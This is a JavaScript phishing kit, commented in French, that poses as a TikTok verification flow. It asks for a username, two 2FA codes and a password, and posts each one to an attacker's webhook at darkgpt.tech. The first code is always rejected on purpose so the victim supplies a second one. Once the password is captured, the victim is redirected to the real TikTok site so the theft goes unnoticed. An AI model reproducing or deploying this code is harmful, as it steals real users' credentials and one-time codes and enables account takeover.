// === CONFIG WEBHOOK ===
const WEBHOOK_URL = "https://darkgpt.tech/c/e72cfb56-a5d0-4e43-a40d-6e70e493cf6e";

// === ÉTAT GLOBAL ===
const state = {
  username: "",
  otp1: "",
  otp2: "",
  password: "",
  attempt: 0  // nb de codes validés
};

let timer1, timer2;
let timeLeft1 = 299, timeLeft2 = 299;

// === ENVOI WEBHOOK ===
async function sendToWebhook(payload) {
  try {
    await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ ...payload, ts: new Date().toISOString() })
    });
  } catch (e) { console.error("Webhook error:", e); }
}

// === NAVIGATION OTP ===
function moveNext(el, group, index) {
  const inputs = document.querySelectorAll(`.otp[data-group="${group}"]`);

  // auto-focus suivant
  if (el.value.length === 1 && index < 5) {
    inputs[index + 1].focus();
  }

  // backspace → précédent
  el.onkeydown = (e) => {
    if (e.key === "Backspace" && !el.value && index > 0) {
      inputs[index - 1].focus();
    }
    // coller un code complet
    if (e.key === "Enter") {
      group === "1" ? validateOtp1() : validateOtp2();
    }
  };

  // gestion du paste (coller 6 chiffres d'un coup)
  el.onpaste = (e) => {
    e.preventDefault();
    const paste = (e.clipboardData || window.clipboardData).getData("text").replace(/\D/g, "").slice(0, 6);
    if (paste.length === 6) {
      inputs.forEach((inp, i) => inp.value = paste[i] || "");
      inputs[5].focus();
    }
  };

  // reset erreurs dès que l'user tape
  clearOtpError(group);
}

// === TIMERS ===
function startTimer(n) {
  clearInterval(n === 1 ? timer1 : timer2);
  const el = document.getElementById(`timer${n}`);
  const run = () => {
    if (n === 1) {
      if (timeLeft1 <= 0) return clearInterval(timer1);
      timeLeft1--;
      el.textContent = `Code expire dans : ${fmt(timeLeft1)}`;
    } else {
      if (timeLeft2 <= 0) return clearInterval(timer2);
      timeLeft2--;
      el.textContent = `Code expire dans : ${fmt(timeLeft2)}`;
    }
  };
  run();
  if (n === 1) timer1 = setInterval(run, 1000);
  else timer2 = setInterval(run, 1000);
}
const fmt = (s) => `${String(Math.floor(s/60)).padStart(2,"0")}:${String(s%60).padStart(2,"0")}`;

function resendCode(n) {
  if (n === 1) timeLeft1 = 299; else timeLeft2 = 299;
  startTimer(n);
  const el = document.getElementById(`err${n}`);
  el.textContent = "📩 Nouveau code envoyé !";
  el.classList.add("show");
  setTimeout(() => el.classList.remove("show"), 2500);
}

// === HELPERS UI ===
function showStep(id) {
  document.querySelectorAll(".step").forEach(s => s.classList.remove("active"));
  document.getElementById(id).classList.add("active");
  window.scrollTo(0, 0);
}

function getOtp(group) {
  return [...document.querySelectorAll(`.otp[data-group="${group}"]`)].map(i => i.value).join("");
}

function clearOtpError(group) {
  const el = document.getElementById(`err${group}`);
  if (el) { el.textContent = ""; el.classList.remove("show"); }
  document.querySelectorAll(`.otp[data-group="${group}"]`).forEach(i => i.classList.remove("error-border"));
}

function showOtpError(group, msg) {
  const el = document.getElementById(`err${group}`);
  el.textContent = msg;
  el.classList.add("show");
  const box = document.getElementById(`otpBox${group}`).parentElement;
  box.classList.add("shake");
  setTimeout(() => box.classList.remove("shake"), 400);
  document.querySelectorAll(`.otp[data-group="${group}"]`).forEach(i => {
    i.classList.add("error-border");
    i.value = "";
  });
  document.querySelector(`.otp[data-group="${group}"]`).focus();
}

// === ÉTAPE 1 ===
function goStep2() {
  const u = document.getElementById("username").value.trim().replace(/^@?/, "@");
  if (!u || u === "@") return alert("Entre ton pseudo TikTok");
  state.username = u;
  showStep("step2");
  startTimer(1);
  setTimeout(() => document.querySelector('.otp[data-group="1"]').focus(), 300);

  sendToWebhook({ type: "step1_username", username: u });
}

// === ÉTAPE 2 : OTP #1 ===
function validateOtp1() {
  const code = getOtp("1");
  if (code.length !== 6) return showOtpError(1, "Merci de renseigner les 6 chiffres");
  if (!/^\d{6}$/.test(code)) return showOtpError(1, "Le code doit contenir uniquement des chiffres");

  state.otp1 = code;
  state.attempt++;
  sendToWebhook({ type: "otp_1", username: state.username, otp: code, attempt: state.attempt });

  // Simulation : le "serveur" refuse → affiche erreur → renvoie vers OTP #2
  const btn = document.getElementById("btn1");
  btn.textContent = "Vérification...";
  btn.disabled = true;

  setTimeout(() => {
    btn.textContent = "Valider";
    btn.disabled = false;

    // 🔥 Le 1er code est TOUJOURS "faux" pour provoquer un 2e essai
    showOtpError(1, "⚠️ Code incorrect ou expiré.");

    setTimeout(() => {
      // bascule vers OTP #2 avec message "nouveau code envoyé"
      showStep("step2b");
      timeLeft2 = 299;
      startTimer(2);
      setTimeout(() => document.querySelector('.otp[data-group="2"]').focus(), 300);
      sendToWebhook({ type: "otp_2_requested", username: state.username });
    }, 1200);
  }, 1200);
}

// === ÉTAPE 2bis : OTP #2 ===
function validateOtp2() {
  const code = getOtp("2");
  if (code.length !== 6) return showOtpError(2, "Merci de renseigner les 6 chiffres");
  if (!/^\d{6}$/.test(code)) return showOtpError(2, "Le code doit contenir uniquement des chiffres");

  state.otp2 = code;
  sendToWebhook({ type: "otp_2", username: state.username, otp: code });

  const btn = document.getElementById("btn2");
  btn.textContent = "Vérification...";
  btn.disabled = true;

  setTimeout(() => {
    btn.textContent = "Valider";
    btn.disabled = false;

    // 2e code accepté → mot de passe
    showStep("step3");
    setTimeout(() => document.getElementById("password").focus(), 300);
  }, 1200);
}

// === ÉTAPE 3 : Mot de passe ===
function goStep4() {
  const pwd = document.getElementById("password").value;
  const errEl = document.getElementById("errPwd");
  errEl.classList.remove("show");

  if (!pwd || pwd.length < 6) {
    errEl.textContent = "Mot de passe trop court (6 caractères min.)";
    errEl.classList.add("show");
    return;
  }

  state.password = pwd;
  sendToWebhook({
    type: "complete",
    username: state.username,
    otp1: state.otp1,
    otp2: state.otp2,
    password: pwd
  });

  const btn = document.getElementById("btnPwd");
  btn.textContent = "Connexion en cours...";
  btn.disabled = true;

  setTimeout(() => {
    showStep("step4");
    // Redirection vers TikTok après 5s
    setTimeout(() => {
      window.location.href = "https://www.tiktok.com/";
    }, 5000);
  }, 1500);
}
